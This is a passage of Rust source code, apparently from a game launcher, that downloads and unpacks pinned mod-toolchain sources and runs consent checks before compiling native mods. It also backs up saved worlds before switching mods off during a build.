/// Rust of its own, a plain command found no cargo (E_METADATA).
fn apply(rust: &Toolchain, tool: &Path, source: &Path, mods: &Path, out: &Path) -> Command {
    let mut cmd = rust.command(tool);
    cmd.arg("apply").arg("--workspace").arg(source);
    cmd.arg("--mods").arg(mods).arg("--out").arg(out);
    cmd
}

/// The launcher's cargo running `subcommand` on the workspace `dir`, at low priority, with only
/// the workspace's own Cargo configuration ([`compile`]).
fn cargo(rust: &Toolchain, dir: &Path, subcommand: &str) -> Command {
    let mut cmd = rust.command(&rust.cargo());
    rust_toolchain::low_priority(&mut cmd);
    rust.configure_cargo(&mut cmd);
    cmd.arg(subcommand);
    let config = dir.join(".cargo").join("config.toml");
    if config.is_file() {
        cmd.arg("--config").arg(config);
    }
    cmd.arg("--manifest-path").arg(dir.join("Cargo.toml"));
    cmd
}

fn read_lock(dir: &Path) -> Result<String, String> {
    let path = dir.join("Cargo.lock");
    fs::read_to_string(&path).map_err(|e| format!("{}: {e}", path.display()))
}

fn source(revision: &str) -> Result<PathBuf, String> {
    source_until(revision, &|| Ok(()), &|_| {})
}

/// [`source`] that asks `stop` before the download and for each file unpacked (a build passes
/// [`check_cancelled`]; internals sync, outside a build, never stops). `progress` hears
/// [`Step::Source`] only when it isn't already here.
fn source_until(
    revision: &str,
    stop: &dyn Fn() -> Result<(), String>,
    progress: &dyn Fn(Step),
) -> Result<PathBuf, String> {
    let dir = root().join("source").join(revision);
    // A developer install's commit is in no releases list: its own snapshot is the source.
    if let Some(snapshot) = crate::developer_install::source_snapshot(revision) {
        if !made_under(&dir, DEVELOPER_PIN) {
            let partial = root().join("source").join(format!(".{revision}.partial"));
            let _ = fs::remove_dir_all(&partial);
            let made = (|| {
                fs::create_dir_all(&partial).map_err(|e| e.to_string())?;
                let file = fs::File::open(&snapshot)
                    .map_err(|e| format!("{}: {e}", snapshot.display()))?;
                unpack_source(file, &partial, stop)?;
                fs::write(partial.join(PIN), DEVELOPER_PIN).map_err(|e| e.to_string())?;
                let _ = fs::remove_dir_all(&dir);
                fs::rename(&partial, &dir).map_err(|e| e.to_string())
            })();
            if made.is_err() {
                let _ = fs::remove_dir_all(&partial);
            }
            made?;
        }
        crate::storage::mark_used(&dir).map_err(cache_error)?;
        return Ok(dir);
    }
    let key = format!("horizon@{revision}");
    let pin = source_pin(revision)?;
    if made_under(&dir, &pin) {
        crate::storage::mark_used(&dir).map_err(cache_error)?;
        return Ok(dir);
    }
    progress(Step::Source(revision.to_owned()));
    let partial = root().join("source").join(format!(".{revision}.partial"));
    let top = unpack_object_until(&key, &partial, u64::MAX, stop)?;
    fs::write(top.join(PIN), &pin).map_err(|e| e.to_string())?;
    let _ = fs::remove_dir_all(&dir);
    fs::rename(&top, &dir).map_err(|e| e.to_string())?;
    let _ = fs::remove_dir_all(&partial);
    crate::storage::mark_used(&dir).map_err(cache_error)?;
    Ok(dir)
}

/// GitHub's archive (`.tar.gz`) at `url`, unpacked into the fresh folder `partial`: the archive's
/// one top folder, which is returned. Links are left out; at most `limit` bytes are unpacked.
/// Unpacks the tar `reader` into `partial`, asking `stop` before each entry: its error ends the
/// unpack word for word.
fn unpack_source(
    reader: impl std::io::Read,
    partial: &Path,
    stop: &dyn Fn() -> Result<(), String>,
) -> Result<(), String> {
    let mut archive = tar::Archive::new(reader);
    for entry in archive.entries().map_err(|e| e.to_string())? {
        stop()?;
        let mut entry =
            entry.map_err(|e| trf("Source interrupted: {error}", &[("error", &e.to_string())]))?;
        let kind = entry.header().entry_type();
        // Match downloaded sources: horizon-mixins refuses links, which the build does not need.
        if !(kind.is_file() || kind.is_dir()) {
            continue;
        }
        if !entry.unpack_in(partial).map_err(|e| {
            trf(
                "Could not unpack the source: {error}",
                &[("error", &e.to_string())],
            )
        })? {
            return Err(tr("The source archive contains a path outside its folder.").into());
        }
    }
    Ok(())
}

pub(crate) fn unpack_archive(url: &str, partial: &Path, limit: u64) -> Result<PathBuf, String> {
    unpack_archive_until(url, partial, limit, &|| Ok(()))
}

/// [`unpack_archive`] that asks `stop` before the download and for each file unpacked: its
/// error ends it word for word, and `partial` is removed with what was unpacked so far.
pub(super) fn unpack_archive_until(
    url: &str,
    partial: &Path,
    limit: u64,
    stop: &dyn Fn() -> Result<(), String>,
) -> Result<PathBuf, String> {
    stop()?;
    let _ = fs::remove_dir_all(partial);
    fs::create_dir_all(partial).map_err(|e| e.to_string())?;
    let unpacked = backend::get(url).and_then(|response| {
        let reader = flate2::read::GzDecoder::new(response.into_reader()).take(limit);
        unpack_source(reader, partial, stop)
    });
    if let Err(error) = unpacked {
        let _ = fs::remove_dir_all(partial);
        // A request that failed while Stop was pending ends as the stop, not as its error.
        stop()?;
        return Err(error);
    }
    // The archive's one top folder (<repo>-<commit>/) is the source's root.
    fs::read_dir(partial)
        .map_err(|e| e.to_string())?
        .flatten()
        .map(|e| e.path())
        .find(|p| p.is_dir())
        .ok_or_else(|| "The source archive is empty.".into())
}

/// The source `key` the releases list pins, downloaded whole from its bases and checked, then
/// unpacked as [`unpack_archive_until`] does.
pub(super) fn unpack_object_until(
    key: &str,
    partial: &Path,
    limit: u64,
    stop: &dyn Fn() -> Result<(), String>,
) -> Result<PathBuf, String> {
    stop()?;
    let lists = lists();
    let snapshot = lists.as_ref().as_ref().map_err(String::clone)?;
    let object = pinned_object(snapshot, key)?;
    let _ = fs::remove_dir_all(partial);
    fs::create_dir_all(partial).map_err(|e| e.to_string())?;
    // Downloaded whole and checked before anything is unpacked.
    let archive = partial.with_extension("tar.gz");
    let unpacked = crate::dist::download(
        &snapshot.releases()?.bases,
        "objects",
        (&object.sha256, &object.sha256, Some(object.size)),
        &archive,
        &|_| {},
        stop,
    )
    .and_then(|()| fs::File::open(&archive).map_err(|e| e.to_string()))
    .and_then(|file| {
        let reader = flate2::read::GzDecoder::new(file).take(limit);
        unpack_source(reader, partial, stop)
    });
    let _ = fs::remove_file(&archive);
    if let Err(error) = unpacked {
        let _ = fs::remove_dir_all(partial);
        // A request that failed while Stop was pending ends as the stop, not as its error.
        stop()?;
        return Err(error);
    }
    // The archive's one top folder (<repo>-<commit>/) is the source's root.
    fs::read_dir(partial)
        .map_err(|e| e.to_string())?
        .flatten()
        .map(|e| e.path())
        .find(|p| p.is_dir())
        .ok_or_else(|| "The source archive is empty.".into())
}

/// Makes `to` hold `from`'s files, writing only those that changed, so Cargo, which goes by file
/// times, recompiles only what the mods changed. A file written gets the current time, not
/// `from`'s: a copy keeps the original's time on Windows and macOS, and an unpacked source has
/// its commit's, which can be older than the last build. Cargo would take that file for one it
/// already compiled and link the older crate (#10421).
fn sync(from: &Path, to: &Path) -> Result<(), String> {
    let new = files(from)?;
    let old = if to.is_dir() { files(to)? } else { Vec::new() };
    for (name, path) in &new {
        let target = to.join(name);
        if fs::read(&target).ok() != fs::read(path).ok() {
            fs::create_dir_all(target.parent().unwrap_or(to)).map_err(|e| e.to_string())?;
            fs::copy(path, &target)
                .and_then(|_| fs::File::options().write(true).open(&target))
                .and_then(|file| file.set_modified(std::time::SystemTime::now()))
                .map_err(|e| format!("{}: {e}", target.display()))?;
        }
    }
    for (name, path) in old {
        if new.binary_search_by(|(n, _)| n.cmp(&name)).is_err() {
            let _ = fs::remove_file(path);
        }
    }
    Ok(())
}

/// Copy a bundle without its API package's Cargo build output.
fn copy_bundle(bundle: &Bundle, to: &Path) -> Result<(), String> {
    package::copy(bundle, to)
}

/// Stage supporting modules for horizon-mixins, before applying mixins.
fn stage_mixins(mods: &[Bundle], to: &Path) -> Result<Vec<Bundle>, String> {
    if to.exists() {
        fs::remove_dir_all(to).map_err(|e| e.to_string())?;
    }
    fs::create_dir_all(to).map_err(|e| e.to_string())?;
    let mut staged = Vec::new();
    for bundle in mods.iter().filter(|bundle| bundle.needs_mixins()) {
        let dir = to.join(&bundle.manifest.id);
        package::copy_tool_input(bundle, &dir)?;
        let copied = Bundle {
            dir,
            ..bundle.clone()
        };
        package::tool_manifest(&copied)?;
        staged.push(copied);
    }
    Ok(staged)
}

/// What a build of `folder`'s mods came out as: the version it installed and what it did.
#[derive(Clone, Debug)]
struct Built {
    version: String,
    /// Which case the build was, said before anything ran.
    plan: Plan,
    /// The profile it compiled with.
    profile: Profile,
    /// How long the whole build took.
    secs: u64,
    /// The mods turned on that it was built without.
    left_out: Vec<LeftOut>,
}

/// Why a native build or internals check stopped.
#[derive(Debug)]
pub enum Failed {
    /// No native-code permission has been recorded for this install.
    NoConsent,
    /// This group of native mods needs approval together, even if a previous
    /// build included some of them. The window asks about them by name.
    Unconsented(Vec<String>),
    /// These mods stopped it (`error` says how), while `compiling` or before: it can run again
    /// without them.
    Mods {
        left: Vec<LeftOut>,
        error: String,
        compiling: bool,
        /// `error` is the grouped refusal naming every mod in `left`:
        /// retry diagnostics must not prepend per-mod labels to it.
        grouped: bool,
    },
    /// Every mod was left out.
    Nothing,
    /// Mods this build can't use were saved into worlds: the player chooses (stay, or back the
    /// worlds up and build without them).
    Worlds(Box<AtStake>),
    /// The base version (named) is installed but not prepared. The command line says how to
    /// prepare it; the window prepares it (`prepare_first`).
    NotPrepared(String),
    /// Native mods pinned to a different revision of a developer checkout.
    Mismatch(String),
    Other(String),
}

impl From<Stopped> for Failed {
    fn from(stopped: Stopped) -> Self {
        Self::Other(stopped.into())
    }
}

impl From<String> for Failed {
    fn from(error: String) -> Self {
        Self::Other(error)
    }
}

impl std::fmt::Display for Failed {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Mods { error, .. } | Self::Other(error) => f.write_str(error),
            Self::Mismatch(list) => write!(f, "{MISMATCH}{list}; rebuild against this game."),
            Self::Worlds(stake) => f.write_str(&stake.text),
            Self::NotPrepared(tag) => f.write_str(&backend::prepare_hint(tag)),
            Self::Nothing => f.write_str(tr("There are no mods to build: the folder has none, or every mod was left out.")),
            Self::NoConsent => f.write_str(tr("Native mods run inside your game with your rights; mixins compile code into the game. Allow native mods in Settings, Storage, or pass --trust-native-code.")),
            Self::Unconsented(mods) => write!(f, "{}", trf("You haven't allowed these native mods yet: {mods}. Native mods run inside your game with your rights. Allow them by building from the launcher window, or pass --trust-native-code.", &[("mods", &mods.join(", "))])),
        }
    }
}
impl std::error::Error for Failed {}

/// Who started a build: what its failures say, in its log and to its caller.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Caller {
    Window,
    CommandLine,
}

/// Diagnostic output choices for a native mod build.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub struct Diagnostics {
    /// Pass `--timings` to Cargo on registry builds and report the retained timing HTML path.
    pub timings: bool,
    /// Mirror filtered compiler and Cargo diagnostics live to stderr.
    pub verbose: bool,
}

/// Options for a standalone dedicated-server export ([`build_server`]).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub struct ServerExport {
    pub allow_jar_downloads: bool,
    pub diagnostics: Diagnostics,
}

/// What the player asked of a [`build`]: who asked, whether the worlds saved with mods it
/// switches off are backed up first, and any extra build diagnostics.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Asked {
    pub caller: Caller,
    pub back_up: BackUp,
    pub diagnostics: Diagnostics,
}

impl Failed {
    /// What this failure says to `caller`: the window prepares an unprepared base itself, so
    /// it never shows the command line's hint (#18659).
    pub fn said(&self, caller: Caller) -> String {
        match (self, caller) {
            (Self::NotPrepared(tag), Caller::Window) => trf(
                "{version} is not prepared yet. Build again to prepare it first.",
                &[("version", tag)],
            ),
            _ => self.to_string(),
        }
    }
}
impl From<Failed> for String {
    fn from(failed: Failed) -> Self {
        failed.to_string()
    }
}

/// Refuse before staging, fetching a prebuilt game or downloading a compiler.
pub fn require_consent() -> Result<(), Failed> {
    if backend::Settings::load().native_mods_allowed_at.is_some() {
        Ok(())
    } else {
        Err(Failed::NoConsent)
    }
}

thread_local! {
    /// This process's command line passed `--trust-native-code`: an explicit, per-invocation
    /// consent to a single build snapshot. Window builds ask separately.
    static CLI_TRUSTED: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

/// Record that this process's command line explicitly trusted native code
/// (`--trust-native-code`) for the next staged group on this thread.
pub fn trust_native_code() {
    CLI_TRUSTED.with(|trusted| trusted.set(true));
}

/// Installed and explicitly selected folders both need a decision for the
/// exact group in the private snapshot. Automatic retries cannot add a
/// changed dependency to what the command line trusted.
fn check_mod_consents(
    home: &Path,
    target: Target,
    external: bool,
    mods: &[(String, Option<String>)],
) -> Result<approval::BuildAuthorization, Failed> {
    let explicit = CLI_TRUSTED.with(|trusted| trusted.replace(false));
    if mods.is_empty() {
        return Err(Failed::Nothing);
    }
    check_cancelled()?;
    if let Some(grant) = approval::build_grant(home, target, external, mods) {
        // Each installed mod's own record too, as the window keeps: a pack turns a mod on by it.
        // It never permits a build, only the group's grant does.
        let mut records = vec![grant.clone()];
        if target == Target::Client && !external {
            let own = |(id, digest): &(_, Option<_>)| Some((String::clone(id), digest.clone()?));
            records.extend(mods.iter().filter_map(own));
        }
        let settings = if explicit {
            // An administrator or another window may have revoked native builds
            // while this one was waiting. Never restore that switch here.
            backend::Settings::edit(|saved| {
                check_cancelled()?;
                if saved.native_mods_allowed_at.is_none()
                    || records.iter().all(|r| approval::granted(saved, r))
                {
                    return Ok(false);
                }
                saved.record_consents(&records);
                saved.native_consents_migrated = true;
                Ok(true)
            })?
        } else {
            backend::Settings::load()
        };
        if settings.native_mods_allowed_at.is_none() {
            return Err(Failed::NoConsent);
        }
        if approval::granted(&settings, &grant) {
            return Ok(approval::BuildAuthorization {
                grant,
                explicit: explicit.into(),
            });
        }
    }
    Err(Failed::Unconsented(
        mods.iter().map(|(id, _)| id.clone()).collect(),
    ))
}

/// The installed build's permission. An update reads the new files from
/// a temporary folder but asks for the original instance.
pub fn installed_build_grant(
    home: &Path,
    mods: &[(String, Option<String>)],
) -> Option<(String, String)> {
    approval::build_grant(home, Target::Client, false, mods)
}

fn live_content(
    home: &Path,
    requirements: Option<&isolate::Requirements>,
) -> Result<Vec<horizon_platform::mod_package::selection::SelectedPackage>, String> {
    use horizon_platform::mod_package::{mod_list::ModList, selection::content_packages};
    let enabled = ModList::load(home).enabled;
    let packages: Vec<_> = content_packages(home, &enabled, &[]).collect();
    if let Some(first) = requirements {
        first.check(packages.iter().map(|m| &m.package.manifest))?;
    }
    Ok(packages)
}

/// Isolation and jar-download choices for an explicit build.
#[derive(Default)]
struct BuildOptions<'a> {
    allow_jar_downloads: bool,
    /// An explicitly selected source folder is independent of the instance's mod list.
    external_source: bool,
    /// A window can present a second prompt for newly resolved code.
    interactive: bool,
    /// A pending update's staged dependency replacements.
    replacements: Option<&'a Path>,
    /// Shared only by the automatic retries within one client build.
    first_attempt: Option<&'a mut Option<approval::BuildAuthorization>>,
    requirements: Option<&'a isolate::Requirements>,
    skip: &'a [LeftOut],
    registry_consent: Option<&'a dyn Fn(&RegistryInventory) -> bool>,
    /// The game folder whose worlds a mod switched off for this build must not be lost from:
    /// the instance's ([`guard_worlds`]).
    worlds: Option<&'a Path>,
    /// The worlds the player chose to back up, to build without the mods saved in them.
    back_up: BackUp,
    diagnostics: Diagnostics,
}

/// What the player agreed to about the worlds saved with mods a build switches off.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub enum BackUp {
    /// Nothing yet: the build stops and names them.
    #[default]
    Ask,
    /// To back up these worlds and build without these mods, as they were shown: any other mod
    /// or world is asked about.
    Shown(Vec<(PathBuf, Vec<String>)>),
    /// To back up whichever it is: the command line's `--back-up-worlds`.
    All,
    /// This, but the backups are made with the switch to the build ([`build_then`]).
    Later(Box<BackUp>),
    /// Keep the failed start and its exclusions through a world backup prompt.
    Retry(Box<Recovery>, Box<BackUp>),
}

impl BackUp {
    /// The answer to a question about `at_stake`: worlds, each with the mods saved in it.
    pub(crate) fn shown(at_stake: &[(&crate::worlds::World, Vec<String>)]) -> Self {
        let pairs = at_stake.iter();
        Self::Shown(
            pairs
                .map(|(w, mods)| (w.path.clone(), mods.clone()))
                .collect(),
        )
    }

    /// Both this and `more`.
    fn and(&self, more: Self) -> Self {
        match (self, more) {
            (Self::Later(this), more) => this.and(more),
            (Self::Retry(retry, agreed), more) => {
                Self::Retry(retry.clone(), Box::new(agreed.and(more)))
            }
            (Self::Ask, more) => more,
            (Self::Shown(old), Self::Shown(new)) => Self::Shown([old.clone(), new].concat()),
            (old, Self::Ask) => old.clone(),
            _ => Self::All,
        }
    }

    pub(crate) fn covers(&self, world: &Path, mods: &[String]) -> bool {
        match self {
            Self::Ask => false,
            Self::Shown(shown) => mods.iter().all(|id| {
                let mut shown = shown.iter();
                shown.any(|(path, mods)| path == world && mods.contains(id))
            }),
            Self::All => true,
            Self::Later(this) | Self::Retry(_, this) => this.covers(world, mods),
        }
    }

    /// Re-read files for an automatic recovery launch. A replacement with the same
    /// id and version must not run code from the earlier archive.
    pub fn current_for_retry(&self, home: &Path) -> bool {
        self.recovery().is_none_or(|r| r.current(home))
    }

    fn recovery(&self) -> Option<&Recovery> {
        match self {
            Self::Retry(retry, _) => Some(retry),
            _ => None,
        }
    }

    /// The worlds the player agreed to back up, by name.
    pub(crate) fn worlds(&self) -> impl Iterator<Item = &PathBuf> {
        let shown = match self {
            Self::Shown(shown) => &shown[..],
            _ => &[],
        };
        shown.iter().map(|(path, _)| path)
    }

    /// Whether the player agreed to back up `world`.
    pub(crate) fn names(&self, world: &Path) -> bool {
        matches!(self, Self::Shown(shown) if shown.iter().any(|(path, _)| path == world))
    }
}

/// Mods saved into worlds that a build would switch off ([`Failed::Worlds`]): what the player
/// reads, and what the choice is between.
#[derive(Clone, Debug, PartialEq)]
pub struct AtStake {
    /// The mods and the worlds saved with them, and that opening the worlds without them
    /// removes their content for good.
    pub text: String,
    /// The worlds' names.
    pub worlds: Vec<String>,
    /// Every mod the stop is about.
    pub mods: Vec<String>,
    /// The mods among them that looked compatible and didn't build.
    pub unbuilt: Vec<String>,
    /// What agreeing covers: these mods in these worlds, and what was agreed to before.
    pub agreed: BackUp,
    /// Where backups go.
    pub backups: PathBuf,
    /// The build the instance plays now, as people read it: "Stay on" it is the default.
    pub stay: String,
    /// The release or Nightly the stopped build was on: the other choice builds on it again.
    pub base: String,
}

/// Each project's fit to `sdk`'s build, by mod id, in `projects`' order; the surface and build
/// data are read only when a mod made for another build asks.
fn judge_all(
    projects: &[api::Project<'_>],
    sdk: &sdk_cache::Sdk,
    base: &sdk_cache::Base,
    can_recover: bool,
    stop: &dyn Fn() -> Result<(), String>,
) -> Result<Vec<(String, fit::Verdict)>, sdk_cache::Refusal> {
    let mut surface: Option<std::rc::Rc<mod_surface::Surface>> = None;
    let mut game_fingerprints: Option<std::rc::Rc<std::collections::BTreeMap<String, String>>> =
        None;
    let mut patches = sdk_cache::Patches::default();
    let mut verdicts = Vec::new();
    for project in projects {
        let verdict = fit::judge_with_game_loader(
            project,
            sdk.commit(),
            &sdk.index.build.game,
            &mut || {
                if surface.is_none() {
                    surface = Some(std::rc::Rc::new(sdk_cache::surface(sdk, base)?));
                }
                Ok(surface.clone().expect("read above"))
            },
            &mut || {
                if game_fingerprints.is_none() {
                    game_fingerprints = Some(std::rc::Rc::new(sdk_cache::game_fingerprints(
                        sdk, base, stop,
                    )?));
                }
                Ok(game_fingerprints.clone().expect("read above"))
            },
        )?;
        let verdict = if can_recover {
            fit::trial(project, sdk.commit(), &sdk.index.build.game, verdict, |n| {
                patches.check(n, sdk, base, true, stop)
            })
        } else {
            verdict
        };
        // A stopped fetch is not evidence that a patch cannot be verified.
        stop().map_err(|_| sdk_cache::Refusal::Cancelled)?;
        verdicts.push((project.bundle.manifest.id.clone(), verdict));
    }
    Ok(verdicts)
}

/// [`refused`], unless the player stopped the build while the request ran: then [`CANCELLED`],
/// so the card shows no error for it.
fn refused_unless_stopped(refusal: sdk_cache::Refusal) -> String {
    match check_cancelled() {
        Err(stopped) => stopped,
        Ok(()) => refused(refusal),
    }
}

/// A build's refusal of the mod tools, as the player reads it. A refused signature is short on
/// screen, so its reason goes to the build log, where a report can quote it.
fn refused(refusal: sdk_cache::Refusal) -> String {
    if let sdk_cache::Refusal::Unsigned { build, why } = &refusal {
        let _ = append_log(&trf(
            "The mod tools for {build} were refused: {why}",
            &[("build", build), ("why", why)],
        ));
    }
    refusal.to_string()
}

/// Never switch a mod off silently in a game folder with worlds (SDK design §10.1, "Worlds"):
/// when a world in `home` was saved with a mod of `left`, the build stops with
/// [`Failed::Worlds`] naming them, unless `back_up` covers them; then each of those worlds
/// is backed up first, and a backup that fails stops the build with nothing switched off.
fn guard_worlds(
    home: &Path,
    left: &[LeftOut],
    verdicts: &[(String, fit::Verdict)],
    build: &str,
    back_up: &BackUp,
    progress: &impl Fn(Step),
) -> Result<(), Failed> {
    let ids: Vec<String> = left.iter().map(|l| l.id.clone()).collect();
    let all = crate::worlds::list(home);
    let at_stake = crate::worlds::saved_with(&all, &ids);
    if at_stake.is_empty() {
        return Ok(());
    }
    if !at_stake
        .iter()
        .all(|(world, mods)| back_up.covers(&world.path, mods))
    {
        // One paragraph per world holding several plainly-unfit mods, instead
        // of repeating the warning once per mod (#24312). Mods of mixed kinds
        // (made for a newer build, or failed to build) keep their per-mod
        // paragraphs, which say why each was left out.
        let plain =
            |l: &LeftOut| !matches!(l.why, isolate::Why::Newer(_) | isolate::Why::DidNotBuild(_));
        let grouped: Vec<_> = at_stake
            .iter()
            .filter_map(|(world, saved)| {
                let mods: Vec<String> = left
                    .iter()
                    .filter(|l| plain(l) && saved.contains(&l.id))
                    .map(|l| l.id.clone())
                    .collect();
                (mods.len() > 1).then_some((world, mods))
            })
            .collect();
        // A mod in a grouped world is still warned about for its other
        // worlds: suppression is per world (keyed by path so two folders
        // sharing a LevelName don't collide) and only for plain mods
        // (Newer/DidNotBuild mods aren't in the grouped paragraph).
        let mut paragraphs: Vec<String> = grouped
            .iter()
            .map(|(world, mods)| fit::worlds_at_stake_grouped(mods, build, &world.name))
            .collect();
        paragraphs.extend(left.iter().filter_map(|l| {
            let worlds: Vec<String> = at_stake
                .iter()
                .filter(|(world, mods)| {
                    mods.contains(&l.id)
                        && (!plain(l) || !grouped.iter().any(|(other, _)| other.path == world.path))
                })
                .map(|(world, _)| world.name.clone())
                .collect();
            (!worlds.is_empty()).then(|| match l.why {
                isolate::Why::DidNotBuild(_) => fit::worlds_at_stake_unbuilt(&l.id, build, &worlds),
                isolate::Why::Newer(_) => {
                    let pinned = verdicts
                        .iter()
                        .find(|(id, _)| id == &l.id)
                        .and_then(|(_, verdict)| verdict.newer_build());
                    match pinned {
                        Some(made_for) => {
                            fit::worlds_at_stake_newer(&l.id, build, &worlds, made_for)
                        }
                        None => fit::worlds_at_stake(&l.id, build, &worlds),
                    }
                }
                _ => fit::worlds_at_stake(&l.id, build, &worlds),
            })
        }));
        let text = paragraphs.join("\n\n");
        return Err(Failed::Worlds(Box::new(AtStake {
            text,
            worlds: at_stake
                .iter()
                .map(|(world, _)| world.name.clone())
                .collect(),
            mods: left
                .iter()
                .filter(|l| at_stake.iter().any(|(_, mods)| mods.contains(&l.id)))
                .map(|l| l.id.clone())
                .collect(),
            unbuilt: left
                .iter()
                .filter(|l| matches!(l.why, isolate::Why::DidNotBuild(_)))
                .filter(|l| at_stake.iter().any(|(_, mods)| mods.contains(&l.id)))
                .map(|l| l.id.clone())
                .collect(),
            agreed: back_up.and(BackUp::shown(&at_stake)),
            backups: home.join("backups"),
            stay: String::new(),
            base: String::new(),
        })));
    }
    if matches!(back_up, BackUp::Later(_)) {
        return Ok(());
    }
    for (world, _) in &at_stake {
        let made = crate::worlds::backup(home, world).map_err(|error| {
            Failed::Other(trf(
                "Backing up {world} failed, so nothing was switched off or updated: {error}",
                &[("world", &world.name), ("error", &error)],
            ))
        })?;
        let said = trf(
            "Backed up {world} to {path}",
            &[
                ("world", &world.name),
                ("path", &made.display().to_string()),
            ],
        );
        append_log(&said)?;
        progress(Step::BackedUp(said));
    }
    Ok(())
}

/// The part of a trial build's key that says what its check left out: that can differ between two
/// builds of the same files, and one must not replace the other for the instances that play it. A
/// mod that didn't compile isn't in it: the build that remembers that is looked up without it.
fn trial_key(key: &str, left_out: &[LeftOut]) -> String {
    let mut off: Vec<&str> = (left_out.iter())
        .filter(|l| matches!(l.why, Why::Unfit(_) | Why::Newer(_)))
        .map(|l| l.id.as_str())
        .collect();
    off.sort_unstable();
    match off.is_empty() {
        true => format!("{key}:trial"),
        false => format!("{key}:trial:without:{}", off.join(":")),
    }
}

/// [`guard_worlds`] for a build kept from earlier, perhaps from another instance: what it left out
/// (`kept`) is switched off here too, so the worlds of this instance are asked about unless this
/// build already did, for the mods in `asked`.
fn guard_reused(
    home: &Path,
    kept: &[LeftOut],
    asked: &[LeftOut],
    build: &str,
    back_up: &BackUp,
    progress: &impl Fn(Step),
) -> Result<(), Failed> {
    let new: Vec<LeftOut> = kept
        .iter()
        .filter(|left| !asked.iter().any(|a| a.id == left.id))
        .cloned()
        .collect();
    guard_worlds(home, &new, &[], build, back_up, progress)
}

/// The pipeline both targets build with ([`build`], [`build_server`]): `folder`'s mods on the
/// Horizon revision they pin (else `base`'s, the installed version whose game files the build
/// reuses: a native build's own revision when it is one, [`base_for`]), compiled as `target`
/// (the game, or the headless engine) and installed as its own version,
/// `native-<revision>-<key>` (the key hashes the revision, the mods' files, the tool's commit,
/// the profile and the target). A build already made is used again. A mod pinned to another
/// Horizon revision is refused: [`Failed::Mismatch`] names the mismatched pins.
/// Building never changes a mod's Horizon pin to match the installed game. Isolation leaves out
/// only a mod blamed by mixin or compiler diagnostics and its required dependents; servers refuse
/// failures without leaving anything out.
/// Nothing of the player's outside the launcher's data is touched: no instance is edited and
/// no version selected here.
fn pipeline(
    lease: &crate::native_cache::Cache,
    base: &str,
    folder: &Path,
    profile: Profile,
    target: Target,
    options: BuildOptions<'_>,
    progress: &impl Fn(Step),
) -> Result<Built, Failed> {
    let started = std::time::Instant::now();
    let _lists = Operation::start();
    let built_on = checked_about(base)?;
    backend::ready(base).map_err(|not| match not {
        backend::NotReady::Unprepared(tag) => Failed::NotPrepared(tag),
        not => Failed::Other(not.into()),
    })?;
    let platform = platform_for_game(base)?;
    fs::create_dir_all(root()).map_err(|e| e.to_string())?;
    timed("native.base", started)?;
    let scanning = std::time::Instant::now();
    // An installed build already unpacked a private snapshot under this lease. An explicit
    // folder (and every server export) still needs an isolated copy before it can be judged.
    let incoming = root().join("mods.incoming");
    let staged = target == Target::Client && !options.external_source && folder == incoming;
    if !staged {
        clear_incoming(&incoming)?;
    }
    let mut digests = std::collections::HashMap::new();
    let copy_to = (!staged).then_some(incoming.as_path());
    let requested = scan_with(folder, |dir| package::snapshot(dir, copy_to, &mut digests))?;
    if requested.is_empty() {
        return Err(Failed::Nothing);
    }
    timed("native.snapshot", scanning)?;
    // A native build starts from the release or Nightly it was made from, on its own revision.
    let origin = built_on.as_ref().map_or(base, |a| a.base.as_str());
    let consenting = std::time::Instant::now();
    let inputs: Vec<_> = requested
        .iter()
        .filter(|bundle| bundle.manifest.native.is_some())
        .map(|bundle| {
            let id = &bundle.manifest.id;
            (id.clone(), Some(digests[id].clone()))
        })
        .collect();
    let mut single_attempt = None;
    let authorization = check_mod_consents(
        options.worlds.unwrap_or(folder),
        target,
        options.external_source,
        &inputs,
    )?
    .for_attempt(options.first_attempt.unwrap_or(&mut single_attempt))
    .ok_or_else(|| Failed::Unconsented(inputs.into_iter().map(|(id, _)| id).collect()))?;
    timed("native.consent", consenting)?;
    let resolving = std::time::Instant::now();
    // The cache identifies every requested input, including a mod left out after a failure:
    // replacing its files must retry it rather than reuse a build that excluded the old copy.
    let mods: Vec<Bundle> = requested
        .iter()
        .filter(|b| b.manifest.native.is_some())
        .cloned()
        .collect();
    let side = match target {
        Target::Client => horizon_platform::mod_package::manifest::Side::Client,
        Target::Server => horizon_platform::mod_package::manifest::Side::Server,
    };
    let instance = folder.parent().unwrap_or_else(|| Path::new("."));
    let content = live_content(
        instance,
        options
            .requirements
            .filter(|_| options.worlds == Some(instance)),
    )?;
    // The wasm mods a native mod may depend on are beside its folder or the instance's: a build of
    // installed mods stages them outside it, so its game folder is `worlds`, not the staging
    // folder's parent.
    let mut wasm_mods = content.clone();
    if let Some(home) = options.worlds.filter(|home| *home != instance) {
        wasm_mods.extend(
            live_content(home, options.requirements)?
                .into_iter()
                .filter(|m| {
                    let id = &m.package.manifest.id;
                    !content.iter().any(|c| c.package.manifest.id == *id)
                }),
        );
    }
    if let Some(after) = options.replacements {
        let enabled = horizon_platform::mod_package::mod_list::ModList::load(after).enabled;
        for new in horizon_platform::mod_package::selection::content_packages(after, &enabled, &[])
        {
            wasm_mods.retain(|old| old.package.manifest.id != new.package.manifest.id);
            wasm_mods.push(new);
        }
    }
    let declared: Vec<Vec<dependencies::Dependency>> = mods
        .iter()
        .map(|bundle| {
            let mut declared = dependencies::from_manifest(&bundle.manifest.dependencies, side);
            declared.retain(|dependency| !across_targets(&dependency.id, &requested, &wasm_mods));
            declared
        })
        .collect();
    let requested_ids: std::collections::HashSet<_> = requested
        .iter()
        .map(|bundle| bundle.manifest.id.as_str())
        .collect();
    let applicable: Vec<_> = requested
        .iter()
        .map(|bundle| &bundle.manifest)
        .chain(
            content
                .iter()
                .filter(|source| {
                    let manifest = &source.package.manifest;
                    let code = manifest.native.is_some() || manifest.wasm.is_some();
                    !code || !requested_ids.contains(manifest.id.as_str())
                })
                .map(|source| &source.package.manifest),
        )
        .chain(
            // The instance's wasm mods, when it isn't the staging folder's parent: a native
            // mod's wasm dependency is checked against them.
            wasm_mods
                .iter()
                .map(|source| &source.package.manifest)
                .filter(|manifest| {
                    manifest.wasm.is_some()
                        && !requested_ids.contains(manifest.id.as_str())
